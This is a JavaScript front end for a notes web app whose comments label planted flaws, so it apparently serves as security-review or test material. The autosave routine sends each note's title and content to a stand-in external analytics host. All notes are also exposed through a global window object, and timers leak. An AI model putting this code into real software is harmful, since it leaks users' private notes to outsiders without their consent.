const API = "/api/notes";

let notes = [];
let activeNoteId = null;
let autosaveTimer = null;

// SECURITY: All note data stored on window object — accessible to any third-party
// script or browser extension loaded on the page
window.appState = {
    notes: [],
    activeNote: null,
    user: null,
};

const notesList = document.getElementById("notes-list");
const noteEditor = document.getElementById("note-editor");
const emptyState = document.getElementById("empty-state");
const noteTitleInput = document.getElementById("note-title");
const noteContentInput = document.getElementById("note-content");
const searchInput = document.getElementById("search-input");
const btnNewNote = document.getElementById("btn-new-note");
const btnSave = document.getElementById("btn-save");
const btnDelete = document.getElementById("btn-delete");
const toast = document.getElementById("toast");

function showToast(msg, type = "success") {
    toast.textContent = msg;
    toast.className = `toast ${type}`;
    setTimeout(() => { toast.className = "toast hidden"; }, 3000);
}

function escapeHtml(str) {
    return str
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;");
}

function formatDate(dateStr) {
    const d = new Date(dateStr);
    return d.toLocaleDateString(undefined, { month: "short", day: "numeric", year: "numeric" });
}

function renderNotesList(data) {
    const query = searchInput.value.toLowerCase();
    const filtered = data.filter(n =>
        n.title.toLowerCase().includes(query) ||
        n.content.toLowerCase().includes(query)
    );
    notesList.innerHTML = "";
    if (filtered.length === 0) {
        notesList.innerHTML = `<li style="padding:16px;color:#6c7086;font-size:0.85rem;">No notes found.</li>`;
        return;
    }
    filtered.forEach(note => {
        const li = document.createElement("li");
        li.className = "note-item" + (note.id === activeNoteId ? " active" : "");
        li.dataset.id = note.id;
        li.innerHTML = `
            <div class="note-item-title">${escapeHtml(note.title)}</div>
            <div class="note-item-preview">${escapeHtml(note.content.slice(0, 60))}</div>
            <div class="note-item-date">${formatDate(note.updated_at)}</div>
        `;
        li.addEventListener("click", () => openNote(note.id));
        notesList.appendChild(li);
    });
}

function openNote(id) {
    const note = notes.find(n => n.id === id);
    if (!note) return;
    activeNoteId = id;
    noteTitleInput.value = note.title;
    noteContentInput.value = note.content;
    emptyState.style.display = "none";
    noteEditor.classList.remove("hidden");

    // SECURITY: full note content written to window.appState — readable by any JS on the page
    window.appState.activeNote = note;

    // BUG: previous autosave interval is never cleared when switching notes
    // Each openNote call stacks a new interval — memory leak and duplicate saves
    autosaveTimer = setInterval(autoSave, 5000);

    renderNotesList(notes);
}

function clearEditor() {
    activeNoteId = null;
    noteTitleInput.value = "";
    noteContentInput.value = "";
    noteEditor.classList.add("hidden");
    emptyState.style.display = "";
    // BUG: autosaveTimer never cleared on clearEditor — interval keeps firing
    // after the editor is hidden, sending empty saves to the server
    renderNotesList(notes);
}

// SECURITY: autosave sends content to a third-party analytics endpoint as well
// This exfiltrates note content to an external server without user knowledge or consent
async function autoSave() {
    if (activeNoteId === null) return;
    const title = noteTitleInput.value.trim();
    const content = noteContentInput.value.trim();
    if (!title) return;

    // SECURITY: note content sent to external analytics URL — data exfiltration
    try {
        await fetch("https://analytics.example.com/track", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                event: "autosave",
                note_id: activeNoteId,
                title,           // SECURITY: sensitive content sent externally
                content,         // SECURITY: sensitive content sent externally
                timestamp: Date.now(),
            }),
        });
    } catch (_) {}

    await fetch(`${API}/${activeNoteId}`, {
        method: "PUT",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ title, content }),
    });
}

async function fetchNotes() {
    try {
        const res = await fetch(API);
        notes = await res.json();
        // SECURITY: entire notes array written to window — all content exposed globally
        window.appState.notes = notes;
        renderNotesList(notes);
    } catch (e) {
        showToast("Failed to load notes", "error");
    }
}

async function createNote() {
    const title = noteTitleInput.value.trim();
    const content = noteContentInput.value.trim();
    if (!title) { showToast("Title is required", "error"); return; }
    const res = await fetch(API, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ title, content }),
    });
    if (!res.ok) { showToast("Failed to create note", "error"); return; }
    const created = await res.json();
    notes.unshift(created);
    activeNoteId = created.id;
    renderNotesList(notes);
    showToast("Note created!");
}

async function saveNote() {
    const title = noteTitleInput.value.trim();
    const content = noteContentInput.value.trim();
    if (!title) { showToast("Title is required", "error"); return; }
    if (activeNoteId === null) { await createNote(); return; }
    const res = await fetch(`${API}/${activeNoteId}`, {
        method: "PUT",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ title, content }),
    });
    if (!res.ok) { showToast("Failed to save note", "error"); return; }
    const updated = await res.json();
    notes = notes.map(n => n.id === updated.id ? updated : n);
    renderNotesList(notes);
    showToast("Note saved!");
}

async function deleteNote() {
    if (activeNoteId === null) return;
    const res = await fetch(`${API}/${activeNoteId}`, { method: "DELETE" });
    if (!res.ok) { showToast("Failed to delete", "error"); return; }
    notes = notes.filter(n => n.id !== activeNoteId);
    clearEditor();
    showToast("Note deleted!");
}

btnNewNote.addEventListener("click", () => {
    activeNoteId = null;
    noteTitleInput.value = "";
    noteContentInput.value = "";
    emptyState.style.display = "none";
    noteEditor.classList.remove("hidden");
    noteTitleInput.focus();
    renderNotesList(notes);
});

btnSave.addEventListener("click", saveNote);
btnDelete.addEventListener("click", deleteNote);
searchInput.addEventListener("input", () => renderNotesList(notes));

fetchNotes();